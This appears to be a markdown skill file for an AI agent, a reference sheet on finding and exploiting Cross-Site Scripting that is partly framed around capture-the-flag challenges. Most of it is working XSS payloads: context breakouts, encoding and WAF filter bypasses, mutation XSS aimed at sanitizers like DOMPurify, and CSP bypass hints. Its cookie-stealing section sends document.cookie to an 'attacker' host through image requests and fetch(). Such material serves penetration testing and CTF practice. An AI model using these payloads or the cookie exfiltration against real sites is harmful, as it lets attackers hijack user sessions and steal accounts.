---
name: xss
description: Cross-Site Scripting detection and exploitation. Covers reflected, stored, and DOM-based XSS with payload construction and filter bypass techniques.
---

# Cross-Site Scripting (XSS)

## Types

- **Reflected**: payload travels in the request and appears in the immediate response. Requires user interaction (clicking a link).
- **Stored**: payload persists on the server (database, log, comment). Executes for every visitor.
- **DOM-based**: payload never reaches the server. Client-side JavaScript writes user input to the DOM unsafely.

## Detection Probes

Start with harmless strings to confirm injection:

```
test<xss123>
test"onmouseover=xss123
test'><xss123>
```

Search the response HTML for `xss123`. If it appears unescaped, XSS is likely. Note the context it appears in.

## Payload Templates

### Basic Script Execution

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<input onfocus=alert(1) autofocus>
<select onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

### Context: Inside HTML Tag Attribute

When input lands inside an attribute value (e.g., `<input value="INPUT">`):

```html
" onfocus=alert(1) autofocus="
" onmouseover=alert(1) "
"><script>alert(1)</script>
```

If single-quoted: adapt quotes accordingly. If unquoted: use space to break out.

### Context: Inside JavaScript

When input appears inside a `<script>` block:

```javascript
';alert(1);//
';alert(1)//  (if single-line comment is enough)
"-alert(1)-"
';document.location='http://attacker/?c='+document.cookie;'
</script><script>alert(1)</script>
```

### Context: Inside URL (href, src, action)

```html
javascript:alert(1)
javascript:alert(document.cookie)
data:text/html,<script>alert(1)</script>
```

## Filter Bypass

### Event Handler Alternatives

When `alert` or common handlers are blocked:

```html
<img src=x onerror=prompt(1)>
<img src=x onerror=confirm(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>  <!-- base64 for alert(1) -->
<svg/onload=alert(1)>
<svg/onload=alert&#40;1&#41;>  <!-- HTML entity encode parentheses -->
```

### Encoding Tricks

```
# HTML entities
<img src=x onerror=alert&#40;1&#41;>
<img src=x onerror=&#97;lert(1)>

# Unicode
<script>\u0061lert(1)</script>

# Hex encoding
<img src=x onerror=eval('\x61lert(1)')>

# URL encoding (in href/src contexts)
<a href="javascript:%61lert(1)">click</a>
```

### Tag Name Bypass

```
# Case variation
<ScRiPt>alert(1)</sCrIpT>
<iMg src=x onerror=alert(1)>

# Null byte insertion (older browsers)
<scr%00ipt>alert(1)</script>

# Self-closing variation
<script/alert(1)></script>

# Backtick for attribute delimiters
<img src=`x` onerror=alert(1)>
```

### WAF Bypass Patterns

```html
<!-- Double encoding -->
%253Cscript%253Ealert(1)%253C/script%253E

<!-- Comment breaking -->
<script>al<!---->ert(1)</script>

<!-- String construction -->
<script>window['al'+'ert'](1)</script>
<script>window[atob('YWxlcnQ')](1)</script>

## DOM-Based XSS Sources and Sinks

**Sources** (user-controllable input):
- `location.href`, `location.search`, `location.hash`
- `document.URL`, `document.referrer`
- `window.name`
- `document.cookie`
- `postMessage` data

**Sinks** (dangerous output points):
- `innerHTML`, `outerHTML`
- `document.write()`, `document.writeln()`
- `eval()`, `setTimeout()`, `setInterval()` with string arg
- `location.assign()`, `location.replace()`
- `jQuery.html()`, `jQuery.append()`, etc.

Test pattern: find a source that flows into a sink without sanitization.

## Cookie Stealing

```html
<script>
new Image().src="http://attacker/collect?c="+document.cookie;
</script>

<script>
fetch("http://attacker/collect?c="+document.cookie);
</script>
```

For cookie exfiltration in CTF contexts, check:
1. `document.cookie` for session tokens or flags
2. HttpOnly cookies cannot be read via JS (look for server-side exfil)
3. Admin bots in CTF challenges visit a URL you provide. Craft a stored XSS that the bot triggers.

## Mutation XSS (mXSS)

Browser HTML parsers normalize malformed HTML before the DOM is built. This can bypass sanitizers:

```html
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<svg><p><style><img src=x onerror=alert(1)>
```

Use these when a sanitizer (DOMPurify, etc.) sees safe HTML but the browser mutates it into something dangerous.

## CTF Patterns

1. Admin bot visits a URL. Store XSS payload, report URL to bot, steal `document.cookie`.
2. Flag may be in the admin's cookie (`document.cookie`), in a page only admin sees (fetch the admin page and exfil the HTML), or in localStorage.
3. Check `/robots.txt`, `/admin`, `/flag` endpoints after getting admin session.
4. CSP bypass: look for `script-src 'unsafe-inline'`, `script-src 'nonce-...'` (predictable nonce?), `default-src 'self'` (JSONP endpoints for bypass?), or overly permissive domains.
